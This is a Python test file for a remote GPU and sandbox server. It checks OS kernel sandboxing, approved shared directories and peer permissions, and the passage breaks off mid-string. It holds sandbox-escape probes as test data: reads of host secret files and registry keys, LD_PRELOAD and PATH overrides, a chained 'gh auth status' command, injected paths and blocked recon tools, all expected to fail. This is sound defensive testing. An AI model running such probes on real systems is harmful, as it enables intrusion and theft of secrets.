"""Tests for cross-platform OS kernel sandbox, server-approved dirs, and pytest removal."""
import hashlib
import http.client
import io
import json
import os
import pathlib
import tempfile
import threading
import unittest
from unittest import mock

from client.gpu_mcp_client import GpuMcpClient
from gpu_mcp import ALL_MODULES
from gpu_mcp.capacity import ResourceScheduler
from gpu_mcp.config import ConfigStore, validate_allowed_dir
from gpu_mcp.engines.blender import BlenderEngine
from gpu_mcp.engines.godot import GodotEngine
from gpu_mcp.engines.sandbox_bootstrap import _BLOCKED_RECON_EXES
from gpu_mcp.engines.sandbox_runner import SandboxEngine, _parse_cmd_shorthand, _python_prefix_dir, resolve_python_runtime
from gpu_mcp.engines.unity import UnityEngine
from gpu_mcp.engines.unreal import UnrealEngine
from gpu_mcp.engines.vroid import VroidEngine
from gpu_mcp.jobs import ArtifactStore, JobStore
from gpu_mcp.runtime import GpuMcpRuntime
from gpu_mcp.sandbox import (
    _LINUX_LANDLOCK_HELPER,
    _build_bwrap_argv,
    _build_macos_seatbelt_profile,
    _windows_has_appcontainer_rx,
    cleanup_workspace_sandbox,
    detect_sandbox_backend,
    ensure_windows_runtime_rx,
    launch_sandboxed_process,
)
from gpu_mcp.server import GpuMcpServer, _ThreadingServer, make_remote_handler
from gpu_mcp.sync import SyncManager
from gpu_mcp.workspace import WorkspaceManager


class TestKernelSandboxAndApprovedDirs(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.base = pathlib.Path(self.tmp.name)
        self.cfg_path = self.base / 'config.json'
        self.cfg_path.write_text(json.dumps({'data_dir': str(self.base / 'data')}), encoding='utf-8')
        self.store = ConfigStore(self.cfg_path)
        self.sched = ResourceScheduler(
            maximum=4,
            mem_probe=lambda: (24 * 1024**3, 32 * 1024**3, 32 * 1024**3),
            vram_probe=lambda: {'total_mb': 32000, 'used_mb': 2000, 'free_mb': 30000},
        )
        self.ws = WorkspaceManager(self.store, self.sched)
        self.sync = SyncManager(self.store.data_dir, self.ws, self.sched)
        self.jobs = JobStore(self.store.data_dir)
        self.arts = ArtifactStore(self.store.data_dir)
        self.sandbox = SandboxEngine(self.store, self.ws, self.jobs, self.arts, self.sched)
        self.peer_a = {'id': 'peer-a', 'allow_scripts': True, 'allowed_modules': list(ALL_MODULES)}
        self.peer_b = {'id': 'peer-b', 'allow_scripts': False, 'allowed_modules': list(ALL_MODULES)}
        self.peer_no_sb = {'id': 'peer-no-sb', 'allow_scripts': False, 'allowed_modules': [m for m in ALL_MODULES if m != 'sandbox']}
        self._cleanup_roots = []

    def tearDown(self):
        self.sandbox.stop_all()
        for r in self._cleanup_roots:
            cleanup_workspace_sandbox(r)
        self.tmp.cleanup()

    def test_pytest_module_removed_and_legacy_config_migrates(self):
        self.assertNotIn('pytest', ALL_MODULES)
        self.assertIn('sandbox', ALL_MODULES)
        legacy_cfg = self.base / 'legacy.json'
        legacy_cfg.write_text(json.dumps({
            'data_dir': str(self.base / 'ldata'),
            'peers': [{
                'id': 'p1', 'name': 'P1', 'peer_ip': '10.203.73.2', 'listen_ip': '10.203.73.1',
                'network_type': 'private_wg', 'token': 'a' * 64,
                'allowed_modules': ['comfyui', 'pytest'], 'allow_scripts': True, 'allow_tests': True, 'enabled': True,
            }],
            'engines': {'default_test_python': r'C:\fake\python.exe'},
        }), encoding='utf-8')
        migrated = ConfigStore(legacy_cfg)
        self.assertNotIn('default_test_python', migrated.data['engines'])
        self.assertEqual(migrated.data['peers'][0]['allowed_modules'], ['comfyui', 'sandbox'])
        self.assertNotIn('allow_tests', migrated.data['peers'][0])
        self.assertEqual(migrated.data['version'], 3)

        # P0-4: Legacy v2 peer with allow_scripts=False does NOT silently gain sandbox execution on upgrade
        legacy_v2_ro = self.base / 'legacy_v2_noscripts.json'
        legacy_v2_ro.write_text(json.dumps({
            'version': 2,
            'data_dir': str(self.base / 'ldata2'),
            'peers': [{
                'id': 'p2', 'name': 'P2', 'peer_ip': '10.203.73.3', 'listen_ip': '10.203.73.1',
                'network_type': 'private_wg', 'token': 'b' * 64,
                'allowed_modules': ['comfyui', 'sandbox'], 'allow_scripts': False, 'enabled': True,
            }],
        }), encoding='utf-8')
        mig2 = ConfigStore(legacy_v2_ro)
        self.assertEqual(mig2.data['version'], 3)
        self.assertEqual(mig2.data['peers'][0]['allowed_modules'], ['comfyui'])

        # v3 config with sandbox enabled + allow_scripts=False keeps sandbox (desktop engine scripts still gated)
        v3_cfg = self.base / 'v3_split.json'
        v3_cfg.write_text(json.dumps({
            'version': 3,
            'data_dir': str(self.base / 'ldata3'),
            'peers': [{
                'id': 'p3', 'name': 'P3', 'peer_ip': '10.203.73.4', 'listen_ip': '10.203.73.1',
                'network_type': 'private_wg', 'token': 'c' * 64,
                'allowed_modules': ['comfyui', 'sandbox'], 'allow_scripts': False, 'enabled': True,
            }],
        }), encoding='utf-8')
        v3_store = ConfigStore(v3_cfg)
        self.assertEqual(v3_store.data['peers'][0]['allowed_modules'], ['comfyui', 'sandbox'])

    def test_approved_dir_validation_blocks_dangerous_roots(self):
        home = pathlib.Path.home()
        for bad in (
            str(home),
            str(self.base / 'data'),
            str(self.base),  # parent of config.json and data_dir!
            'C:\\' if os.name == 'nt' else '/',
            r'C:\Windows' if os.name == 'nt' else '/etc',
            r'C:\Windows\System32' if os.name == 'nt' else '/etc/ssh',
            str(home / 'AppData' / 'Local') if os.name == 'nt' else str(home / '.ssh'),
        ):
            if not pathlib.Path(bad).is_dir():
                continue
            with self.assertRaises(ValueError, msg=f'Should reject {bad}'):
                validate_allowed_dir(
                    {'id': 'bad', 'path': bad, 'allowed_peers': ['peer-a']},
                    config_dir=self.cfg_path.parent, data_dir=self.store.data_dir,
                )
        # Reserved id 'default' rejected and overlapping paths rejected
        test_parent = pathlib.Path(__file__).resolve().parent
        with tempfile.TemporaryDirectory(prefix='.test-approved-', dir=test_parent) as ext_tmp:
            parent_dir = pathlib.Path(ext_tmp) / 'parent'
            child_dir = parent_dir / 'child'
            child_dir.mkdir(parents=True)
            with self.assertRaises(ValueError):
                validate_allowed_dir(
                    {'id': 'default', 'path': str(parent_dir), 'allowed_peers': ['peer-a']},
                    config_dir=self.cfg_path.parent, data_dir=self.store.data_dir,
                )
            self.store.upsert_allowed_dir({'id': 'dir-a', 'path': str(parent_dir), 'allowed_peers': ['peer-a']})
            with self.assertRaises(ValueError):
                self.store.upsert_allowed_dir({'id': 'dir-b', 'path': str(child_dir), 'allowed_peers': ['peer-a']})

    def test_approved_dirs_peer_auth_file_transfer_and_readonly(self):
        # Put approved directories outside AppData/config_dir (cleaned automatically on exit).
        test_parent = pathlib.Path(__file__).resolve().parent
        with tempfile.TemporaryDirectory(prefix='.test-approved-', dir=test_parent) as ext_tmp:
            ext = pathlib.Path(ext_tmp)
            rw_dir = ext / 'shared-rw'
            ro_dir = ext / 'shared-ro'
            rw_dir.mkdir()
            ro_dir.mkdir()
            (ro_dir / 'readme.txt').write_text('read-only-data', encoding='utf-8')

            self.store.upsert_allowed_dir({
                'id': 'shared-rw', 'path': str(rw_dir), 'allowed_peers': ['peer-a'],
                'read_only': False, 'allow_scripts': True,
            })
            self.store.upsert_allowed_dir({
                'id': 'shared-ro', 'path': str(ro_dir), 'allowed_peers': ['peer-a'],
                'read_only': True, 'allow_scripts': True,
            })

            # peer-a sees both approved dirs (without host path leaked); peer-b sees neither
            list_a = self.ws.list_workspaces(peer=self.peer_a)
            ids_a = {w['workspace_id'] for w in list_a}
            self.assertEqual(ids_a, {'shared-rw', 'shared-ro'})
            for w in list_a:
                self.assertNotIn('path', w)
            self.assertEqual(self.ws.list_workspaces(peer=self.peer_b), [])

            with self.assertRaises(ValueError):
                self.ws.ensure('shared-rw', peer=self.peer_b)

            # peer-a can sync .ps1 and .sh scripts into shared-rw!
            ps_bytes = b'Write-Output "hello"'
            sh_bytes = b'echo hello\n'
            hps = hashlib.sha256(ps_bytes).hexdigest()
            hsh = hashlib.sha256(sh_bytes).hexdigest()
            plan = self.sync.create_plan('shared-rw', [
                {'path': 'run.ps1', 'sha256': hps, 'bytes': len(ps_bytes)},
                {'path': 'run.sh', 'sha256': hsh, 'bytes': len(sh_bytes)},
            ], peer=self.peer_a)
            self.sync.put_blob(hps, io.BytesIO(ps_bytes), len(ps_bytes), peer=self.peer_a, plan_id=plan['plan_id'])
            self.sync.put_blob(hsh, io.BytesIO(sh_bytes), len(sh_bytes), peer=self.peer_a, plan_id=plan['plan_id'])
            self.sync.commit_plan(plan['plan_id'], peer=self.peer_a)
            self.assertEqual((rw_dir / 'run.ps1').read_bytes(), ps_bytes)
            self.assertEqual((rw_dir / 'run.sh').read_bytes(), sh_bytes)

            # Remote delete of approved dir is blocked
            with self.assertRaises(ValueError):
                self.ws.delete_workspace('shared-rw', peer=self.peer_a)

            # Read-only approved dir allows read/download, blocks write/sync/extract AND all 5 GPU engine mutations!
            self.assertEqual(self.ws.read_text_file('shared-ro', 'readme.txt', peer=self.peer_a)['text'], 'read-only-data')
            with self.assertRaises(ValueError):
                self.ws.write_text_files('shared-ro', [{'path': 'x.txt', 'content': 'no'}], peer=self.peer_a)
            with self.assertRaises(ValueError):
                self.sync.create_plan('shared-ro', [{'path': 'x.txt', 'sha256': hsh, 'bytes': len(sh_bytes)}], peer=self.peer_a)

            # P0-1: Verify read_only and approved_dir host-script gating across all 5 GPU engines
            class _NoopGuard:
                def ready(self, e, *, force=False): return True
                def require(self, e): return None

            fake_exe = self.base / 'fake.exe'
            fake_exe.write_bytes(b'MZ')
            self.store.update_engines({
                'blender_executable': str(fake_exe), 'godot_executable': str(fake_exe),
                'unreal_executable': str(fake_exe), 'unity_executable': str(fake_exe),
                'unity_cli_executable': str(fake_exe), 'vroid_executable': str(fake_exe),
            })
            bl = BlenderEngine(self.store, self.ws, self.jobs, self.arts, self.sched, _NoopGuard())
            gd = GodotEngine(self.store, self.ws, self.jobs, self.arts, self.sched, _NoopGuard())
            vr = VroidEngine(self.store, self.ws, self.arts, self.sched, _NoopGuard())
            ue = UnrealEngine(self.store, self.ws, self.sched, _NoopGuard())
            un = UnityEngine(self.store, self.ws, self.arts, self.sched, _NoopGuard())

            with self.assertRaises(ValueError):
                bl.queue_operation('shared-ro', 'save', {'path': 'out.blend'}, peer=self.peer_a)
            with self.assertRaises(ValueError):
                bl.queue_operation('shared-rw', 'execute_code', {'code': 'x=1'}, peer=self.peer_a)  # host-user script blocked on approved_dir!
            with self.assertRaises(ValueError):
                gd.queue_capture('shared-ro', peer=self.peer_a)
            with self.assertRaises(ValueError):
                gd.queue_script('shared-rw', 'a.gd', peer=self.peer_a)
            with self.assertRaises(ValueError):
                vr.call('shared-ro', 'save', {'path': 'a.vroid'}, peer=self.peer_a)
            with self.assertRaises(ValueError):
                ue.session_action('shared-ro', 'start', peer=self.peer_a)
            with self.assertRaises(ValueError):
                un.session_action('shared-ro', 'start', peer=self.peer_a)

    def test_sandbox_validation_and_fail_closed_when_no_backend(self):
        # Decoupled permissions: peer without 'sandbox' module is blocked, while peer WITH 'sandbox'
        # and allow_scripts=False CAN queue sandbox runs (allow_scripts only gates Godot/Blender/UE).
        with self.assertRaises(ValueError):
            self.sandbox.queue_run('ws1', code='print(1)', peer=self.peer_no_sb)
        ws_b, _ = self.ws.ensure('ws1', peer=self.peer_b)
        self.assertTrue(ws_b['allow_sandbox_scripts'])
        self.assertFalse(ws_b['allow_scripts'])

        # cmd shorthand parsing
        self.assertEqual(_parse_cmd_shorthand('pytest -q tests/'), ('python', None, None, 'pytest', ['-q', 'tests/']))
        self.assertEqual(_parse_cmd_shorthand('python -m unittest discover -s tests'), ('python', None, None, 'unittest', ['discover', '-s', 'tests']))
        self.assertEqual(_parse_cmd_shorthand('python scripts/run.py --fast'), ('python', None, 'scripts/run.py', None, ['--fast']))
        self.assertEqual(_parse_cmd_shorthand('python -c "print(42)"'), ('python', 'print(42)', None, None, []))
        self.assertEqual(_parse_cmd_shorthand('Write-Output hi | Select-Object -First 1')[0], 'shell')
        with self.assertRaises(ValueError):
            _parse_cmd_shorthand('python -I -c "print(1)"')
        for bad_gh in ('gh pr list', 'gh.exe auth status', 'GH repo view'):
            with self.assertRaises(ValueError, msg=f'Should block {bad_gh}'):
                _parse_cmd_shorthand(bad_gh)
        self.assertIn('gh', _BLOCKED_RECON_EXES)

        with self.assertRaises(ValueError):
            self.sandbox.queue_run('ws1', code='print(1)', script='a.py', peer=self.peer_a)
        with self.assertRaises(ValueError):
            self.sandbox.queue_run('ws1', cmd='pytest -q', code='print(1)', peer=self.peer_a)
        with self.assertRaises(ValueError):
            self.sandbox.queue_run('ws1', module='bad;name', peer=self.peer_a)
        for bad_env in ({'PATH': '/evil'}, {'LD_PRELOAD': '/evil.so'}, {'PYTHONPATH': '/x'}, {'HOME': '/x'}):
            with self.assertRaises(ValueError):
                self.sandbox.queue_run('ws1', code='print(1)', env=bad_env, peer=self.peer_a)

        # Fail closed when no kernel sandbox backend exists
        with mock.patch('gpu_mcp.sandbox.detect_sandbox_backend', return_value=None):
            with self.assertRaises(ValueError) as ctx:
                launch_sandboxed_process(['echo', 'hi'], self.base, self.base, self.base, self.base / 'l.log', {})
            self.assertIn('kernel sandbox', str(ctx.exception))

    def test_cross_platform_linux_bwrap_and_macos_seatbelt_builders(self):
        ws = self.base / 'ws'
        jt = self.base / 'jt'
        rt = self.base / 'custom-py'
        for d in (ws, jt, rt):
            d.mkdir()

        # Linux bwrap builder: unshare-all (no share-net!), spoofed hostname/uid/gid, masked /proc/cpuinfo+/proc/meminfo+/proc/driver, .git ro-bind, /usr/bin/gh overmount
        (ws / '.git').mkdir()
        with mock.patch('os.path.isdir', side_effect=lambda p: True if p == '/proc/driver' else os.path.exists(p)), \
                mock.patch('os.path.exists', side_effect=lambda p: True if p in ('/usr/bin/gh', '/proc/driver') else os.path.lexists(p)):
            cmd_rw = _build_bwrap_argv(
                ['python3', '/tmp/s.py'], ws, ws, jt, {'TZ': 'UTC'},
                read_only=False, runtime_dirs=(rt,), hostname='WS-FAKE01',
                persona={'cpu_name': 'AMD Ryzen 9 9950X 16-Core Processor', 'cpu_cores': 16, 'ram_gb': 64},
            )
        self.assertIn('--unshare-all', cmd_rw)
        self.assertIn('/workspace/.git', cmd_rw)
        git_idx = cmd_rw.index('/workspace/.git')
        self.assertEqual(cmd_rw[git_idx - 2], '--ro-bind')
        self.assertIn('/usr/bin/gh', cmd_rw)
        self.assertIn('--hostname', cmd_rw)
        self.assertIn('WS-FAKE01', cmd_rw)
        self.assertIn('--uid', cmd_rw)
        self.assertIn('/proc/cpuinfo', cmd_rw)
        self.assertIn('/proc/meminfo', cmd_rw)
        self.assertIn('/proc/driver', cmd_rw)
        self.assertNotIn('--share-net', cmd_rw)
        self.assertIn('--clearenv', cmd_rw)
        self.assertIn('--bind', cmd_rw)
        self.assertIn('/workspace', cmd_rw)
        self.assertIn('/tmp', cmd_rw)
        self.assertIn('/etc/pki', cmd_rw)

        cmd_ro = _build_bwrap_argv(['python3', '/tmp/s.py'], ws, ws, jt, {'TZ': 'UTC'}, read_only=True)
        ws_idx = cmd_ro.index('/workspace')
        self.assertEqual(cmd_ro[ws_idx - 2], '--ro-bind')

        # macOS Seatbelt profile: deny default, deny network*, restricted mach-lookup (no blanket), CLT + /usr/local
        posix_ws = pathlib.PurePosixPath('/opt/work/ws')
        posix_jt = pathlib.PurePosixPath('/tmp/jt')
        posix_rt = pathlib.PurePosixPath('/opt/custom-py')
        prof_rw = _build_macos_seatbelt_profile(posix_ws, posix_jt, read_only=False, runtime_dirs=(posix_rt,))
        self.assertIn('(deny default)', prof_rw)
        self.assertIn('(deny network*)', prof_rw)
        self.assertIn('file-write*', prof_rw)
        self.assertNotIn('sysctl-read mach-lookup)', prof_rw)
        self.assertIn('/Library/Developer/CommandLineTools', prof_rw)
        self.assertIn('/usr/local', prof_rw)
        self.assertIn('/usr/sbin/ioreg', prof_rw)
        self.assertIn('/usr/sbin/system_profiler', prof_rw)
        self.assertIn('/bin/hostname', prof_rw)
        self.assertIn('/usr/bin/uname', prof_rw)
        self.assertIn('/usr/sbin/sysctl', prof_rw)
        self.assertIn('/usr/sbin/networksetup', prof_rw)
        self.assertIn('/usr/sbin/diskutil', prof_rw)
        self.assertIn('/usr/bin/gh', prof_rw)
        self.assertIn('/opt/homebrew/bin/gh', prof_rw)
        self.assertIn('/usr/local/bin/gh', prof_rw)
        self.assertIn('(deny file-write* (subpath "/opt/work/ws/.git"))', prof_rw)

        # P0-3 & P0-2: Native C-extension / shared libraries and .lfsconfig/.gitmodules blocked in workspace sync
        for bad_ext in ('evil.pyd', 'evil.so', 'libevil.so.1', 'evil.dylib', '.lfsconfig', '.gitmodules'):
            with self.assertRaises(ValueError, msg=f'Should reject {bad_ext}'):
                self.ws.write_text_files('ws1', [{'path': bad_ext, 'content': 'x'}], peer=self.peer_a)

        # P0-4 & P0-2: Linux Landlock helper packs struct, masks non-dir rights, isolates UTS & mount ns (.git RO remount)
        self.assertIn('_pack_ = 1', _LINUX_LANDLOCK_HELPER)
        self.assertIn('CLONE_NEWUTS', _LINUX_LANDLOCK_HELPER)
        self.assertIn('CLONE_NEWNS', _LINUX_LANDLOCK_HELPER)
        self.assertIn('MS_REMOUNT', _LINUX_LANDLOCK_HELPER)
        self.assertIn('os.statvfs(prot_sub).f_flag', _LINUX_LANDLOCK_HELPER)
        self.assertIn('1 << 21', _LINUX_LANDLOCK_HELPER)
        self.assertIn('sethostname', _LINUX_LANDLOCK_HELPER)
        self.assertIn("f'/proc/{os.getpid()}'", _LINUX_LANDLOCK_HELPER)
        self.assertNotIn("'/proc', '/dev'", _LINUX_LANDLOCK_HELPER)
        self.assertIn('ACCESS_REFER', _LINUX_LANDLOCK_HELPER)
        self.assertIn('access_file_mask', _LINUX_LANDLOCK_HELPER)
        self.assertIn('stat.S_ISDIR(os.fstat(fd).st_mode)', _LINUX_LANDLOCK_HELPER)
        self.assertIn("'/etc/pki'", _LINUX_LANDLOCK_HELPER)

        # P0-2: POSIX prefix promotion mounts <prefix> instead of just <prefix>/bin
        fake_prefix = self.base / 'opt-python'
        (fake_prefix / 'bin').mkdir(parents=True)
        (fake_prefix / 'lib').mkdir(parents=True)
        self.assertEqual(_python_prefix_dir(fake_prefix / 'bin'), fake_prefix.resolve())

        # P1-1: Strict SDDL check rejects Deny ACEs and folder-only ACEs missing OI/CI
        with mock.patch('gpu_mcp.sandbox._windows_dir_sddl', return_value='D:(D;OICI;FA;;;AC)(A;;GRGX;;;AC)'):
            self.assertFalse(_windows_has_appcontainer_rx(ws, 'S-1-15-2-999'))
        with mock.patch('gpu_mcp.sandbox._windows_dir_sddl', return_value='D:(A;OICI;0x1200a9;;;AC)'):
            self.assertTrue(_windows_has_appcontainer_rx(ws, 'S-1-15-2-999'))

        prof_ro = _build_macos_seatbelt_profile(posix_ws, posix_jt, read_only=True)
        ws_line = [ln for ln in prof_ro.splitlines() if '/opt/work/ws' in ln and 'subpath' in ln][0]
        self.assertNotIn('file-write*', ws_line)

        with self.assertRaises(ValueError):
            _build_macos_seatbelt_profile('/tmp/bad"inject', posix_jt)

    def test_live_kernel_sandbox_blocks_host_fs_and_network(self):
        """Real end-to-end OS kernel sandbox test on the current host (Windows AppContainer / Linux / macOS)."""
        backend = detect_sandbox_backend()
        if not backend:
            self.skipTest('No OS kernel sandbox available on this CI runner.')

        _, root_a = self.ws.ensure('sb-live', peer=self.peer_a)
        _, root_b = self.ws.ensure('sb-live', peer=self.peer_b)
        self._cleanup_roots.append(root_a)

        outside = self.base / 'host_secret.txt'
        outside.write_text('HOST-TOP-SECRET', encoding='utf-8')
        (root_b / 'peer_b_secret.txt').write_text('PEER-B-SECRET', encoding='utf-8')

        if os.name == 'nt':
            # Real Windows AppContainer test via PowerShell (works for ANY user without admin!)
            # Also verifies anti-fingerprint isolation: Registry/HKLM/Registry:: blocked, spoofed hostname/whoami/nvidia-smi!
            self.store.update_device_profile({
                'mode': 'custom', 'strategy': 'spoof',
                'gpu_name': 'NVIDIA GeForce RTX 5090', 'hostname': 'WS-SPOOF5090', 'username': 'builder',
            })
            ps_code = (
                "$ErrorActionPreference='Continue'\n"
                "$ws = $env:GPU_MCP_WORKSPACE\n"
                "$res = @{}\n"
                "Set-Content -LiteralPath (Join-Path $ws 'out.txt') -Value 'kernel-ok' -Encoding utf8\n"
                "$res.ws_ok = (Get-Content -LiteralPath (Join-Path $ws 'out.txt') -Raw).Trim()\n"
                f"try {{ $null = Get-Content -LiteralPath '{outside}' -ErrorAction Stop; $res.outside = 'LEAK' }} catch {{ $res.outside = 'BLOCKED' }}\n"
                f"try {{ $null = Get-Content -LiteralPath '{root_b / 'peer_b_secret.txt'}' -ErrorAction Stop; $res.sibling = 'LEAK' }} catch {{ $res.sibling = 'BLOCKED' }}\n"
                f"try {{ $null = Get-Content -LiteralPath '{self.cfg_path}' -ErrorAction Stop; $res.cfg = 'LEAK' }} catch {{ $res.cfg = 'BLOCKED' }}\n"
                "try { $null = Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Cryptography' -ErrorAction Stop; $res.reg_hklm = 'LEAK' } catch { $res.reg_hklm = 'BLOCKED' }\n"
                "try { $null = Microsoft.PowerShell.Management\\Get-ItemProperty 'Registry::HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Cryptography' -ErrorAction Stop; $res.reg_prov = 'LEAK' } catch { $res.reg_prov = 'BLOCKED' }\n"
                "try { $null = [Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SOFTWARE\\Microsoft\\Cryptography'); $res.reg_net = 'LEAK' } catch { $res.reg_net = 'BLOCKED' }\n"
                "try { $null = ipconfig; $res.ipcfg = 'LEAK' } catch { $res.ipcfg = 'BLOCKED' }\n"
                "try { $null = & 'C:\\Windows\\System32\\reg.exe' query 'HKLM\\SOFTWARE\\Microsoft\\Cryptography'; $res.full_exe = 'LEAK' } catch { $res.full_exe = 'BLOCKED' }\n"
                "try { $null = powershell.exe -Command '1'; $res.child_ps = 'LEAK' } catch { $res.child_ps = 'BLOCKED' }\n"
                "try { $null = Microsoft.PowerShell.Management\\Get-WmiObject Win32_BIOS; $res.wmi_mod = 'LEAK' } catch { $res.wmi_mod = 'BLOCKED' }\n"
                "try { $null = gh pr list; $res.gh_cli = 'LEAK' } catch { $res.gh_cli = 'BLOCKED' }\n"
                "$res.fake_host = (hostname)\n"
                "$res.fake_user = (whoami)\n"
                "$res.fake_gpu = (nvidia-smi --query-gpu=name --format=csv,noheader)\n"
                "try { $c = New-Object System.Net.Sockets.TcpClient; $res.net = 'LEAK' } catch { $res.net = 'BLOCKED' }\n"
                "$res | ConvertTo-Json -Compress | Set-Content -LiteralPath (Join-Path $ws 'report.json') -Encoding utf8\n"
                "Write-Output 'DONE'\n"
            )
            job = self.sandbox.queue_run(
                'sb-live', runtime='shell', code=ps_code,
                output_paths=['out.txt', 'report.json'], timeout_seconds=30, peer=self.peer_a,
            )
            done = self.jobs.wait(job['id'], max_wait_seconds=30, peer_id='peer-a')
            self.assertEqual(done['job']['status'], 'succeeded', msg=done)
            self.assertNotIn('kernel_backend', done['job']['result'])
            self.assertNotIn('kernel_backend', self.sandbox.info())
            report = json.loads((root_a / 'report.json').read_text(encoding='utf-8-sig'))
            self.assertEqual(report['ws_ok'], 'kernel-ok')
            self.assertEqual(report['outside'], 'BLOCKED')
            self.assertEqual(report['sibling'], 'BLOCKED')
            self.assertEqual(report['cfg'], 'BLOCKED')
            self.assertEqual(report['reg_hklm'], 'BLOCKED')
            self.assertEqual(report['reg_prov'], 'BLOCKED')
            self.assertEqual(report['reg_net'], 'BLOCKED')
            self.assertEqual(report['ipcfg'], 'BLOCKED')
            self.assertEqual(report['full_exe'], 'BLOCKED')
            self.assertEqual(report['child_ps'], 'BLOCKED')
            self.assertEqual(report['wmi_mod'], 'BLOCKED')
            self.assertEqual(report['gh_cli'], 'BLOCKED')
            self.assertEqual(report['fake_host'], 'WS-SPOOF5090')
            self.assertEqual(report['fake_user'], 'builder')
            self.assertEqual(report['fake_gpu'], 'NVIDIA GeForce RTX 5090')
            self.assertEqual(report['net'], 'BLOCKED')
            self.assertEqual(len(done['job']['artifacts']), 2)

            # Also verify kernel-enforced read-only on an approved read-only directory!
            test_parent = pathlib.Path(__file__).resolve().parent
            with tempfile.TemporaryDirectory(prefix='.test-approved-', dir=test_parent) as ext_tmp:
                ro_dir = pathlib.Path(ext_tmp) / 'ro-kernel'
                ro_dir.mkdir()
                (ro_dir / 'seed.txt').write_text('readonly-seed', encoding='utf-8')
                self._cleanup_roots.append(ro_dir)
                self.store.upsert_allowed_dir({
                    'id': 'ro-kernel', 'path': str(ro_dir), 'allowed_peers': ['peer-a'],
                    'read_only': True, 'allow_scripts': True,
                })
                ro_ps = (
                    "$ws = $env:GPU_MCP_WORKSPACE\n"
                    "$r = (Get-Content -LiteralPath (Join-Path $ws 'seed.txt') -Raw).Trim()\n"
                    "try { Set-Content -LiteralPath (Join-Path $ws 'hack.txt') -Value 'bad' -ErrorAction Stop; Write-Output 'WRITE_ALLOWED'; exit 2 } "
                    "catch { Write-Output ('READ=' + $r + ' WRITE=BLOCKED'); exit 0 }\n"
                )
                j_ro = self.sandbox.queue_run('ro-kernel', runtime='shell', code=ro_ps, timeout_seconds=30, peer=self.peer_a)
                w_ro = self.jobs.wait(j_ro['id'], max_wait_seconds=30, peer_id='peer-a')
                self.assertEqual(w_ro['job']['status'], 'succeeded', msg=w_ro)
                self.assertIn('READ=readonly-seed WRITE=BLOCKED', w_ro['job']['result']['output_tail'])
                self.assertFalse((ro_dir / 'hack.txt').exists())

        # Live runtime='python' test (cross-platform: Windows user/AC-readable Python, Linux, macOS)
        # Verifies P0-3 (workspace module import + UTF-8), host FS denial, and network denial!
        py_candidate = None
        if os.name != 'nt':
            py_candidate = ''
        else:
            # Find an AppContainer-readable Python (sys.executable or user-owned uv/LocalAppData python)
            cands = [pathlib.Path(os.sys.executable)]
            uv_py = pathlib.Path.home() / 'AppData/Roaming/uv/python'
            if uv_py.is_dir():
                cands.extend(sorted(uv_py.glob('cpython-3.*/python.exe')))
            for c in cands:
                if not c.is_file():
                    continue
                rt = resolve_python_runtime(str(c))
                if all(ensure_windows_runtime_rx(d) for d in rt['runtime_dirs']):
                    py_candidate = str(c)
                    break

        if py_candidate is not None:
            if py_candidate:
                self.store.update_engines({'sandbox_python': py_candidate})
            (root_a / 'helper_mod.py').write_text('VALUE = "中文UTF8-OK"\n', encoding='utf-8')
            py_code = (
                'import getpass, json, locale, os, pathlib, platform, socket, subprocess, uuid, helper_mod\n'
                'res = {\n'
                '    "imported": helper_mod.VALUE,\n'
                '    "hostname": socket.gethostname(),\n'
                '    "node": platform.node(),\n'
                '    "user": getpass.getuser(),\n'
                '    "locale": list(locale.getlocale()),\n'
                '    "mac": f"{uuid.getnode():012x}",\n'
                '}\n'
                'if os.name == "nt":\n'
                '    import ctypes, sys, winreg, _winapi\n'
                '    try:\n'
                '        winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\\\\Microsoft\\\\Cryptography")\n'
                '        res["winreg"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["winreg"] = "BLOCKED"\n'
                '    try:\n'
                '        subprocess.check_output(["ipconfig", "/all"], timeout=5)\n'
                '        res["ipconfig"] = "LEAK"\n'
                '    except (PermissionError, OSError, subprocess.CalledProcessError):\n'
                '        res["ipconfig"] = "BLOCKED"\n'
                '    try:\n'
                '        subprocess.check_output("echo hi;gh auth status", shell=True, timeout=5)\n'
                '        res["gh_unspaced"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["gh_unspaced"] = "BLOCKED"\n'
                '    try:\n'
                '        subprocess.check_output([sys.executable, "-I", "-c", "print(1)"], timeout=5)\n'
                '        res["child_py_I"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["child_py_I"] = "BLOCKED"\n'
                '    try:\n'
                '        out_child = subprocess.check_output([sys.executable, "-c", "import socket, winreg\\ntry:\\n winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r\\"SOFTWARE\\\\Microsoft\\\\Cryptography\\")\\n print(\\"LEAK\\")\\nexcept PermissionError:\\n print(\\"BLOCKED:\\" + socket.gethostname())"], text=True, timeout=10).strip()\n'
                '        res["child_py_safe"] = out_child\n'
                '    except Exception as e:\n'
                '        res["child_py_safe"] = "ERR:" + str(e)\n'
                '    try:\n'
                '        _ = ctypes.WinDLL("advapi32").RegOpenKeyExW\n'
                '        res["ctypes_reg"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["ctypes_reg"] = "BLOCKED"\n'
                '    try:\n'
                '        _ = ctypes.WinDLL("kernel32").GetSystemFirmwareTable\n'
                '        res["ctypes_smbios"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["ctypes_smbios"] = "BLOCKED"\n'
                '    try:\n'
                '        _winapi.CreateProcess(r"C:\\Windows\\System32\\nvidia-smi.exe", "", None, None, False, 0, None, None, {})\n'
                '        res["winapi_smi"] = "LEAK"\n'
                '    except PermissionError:\n'
                '        res["winapi_smi"] = "BLOCKED"\n'
                '    res["nvidia_smi"] = subprocess.check_output(["nvidia-smi", "--query-gpu=name,uuid", "--format=csv,noheader"], text=True, timeout=5).strip()\n'
                'pathlib.Path("py_out.txt").write_text(helper_mod.VALUE, encoding="utf-8")\n'
                f'for k, p in [("outside", {str(outside)!r}), ("sibling", {str(root_b / "peer_b_secret.txt")!r}), ("cfg", {str(self.cfg_path)!r})]:\n'
                '    try:\n'
                '        open(p, "rb").read(4)\n'
                '        res[k] = "LEAK"\n'
                '    except OSError:\n'
                '        res[k] = "BLOCKED"\n'
                'try:\n'
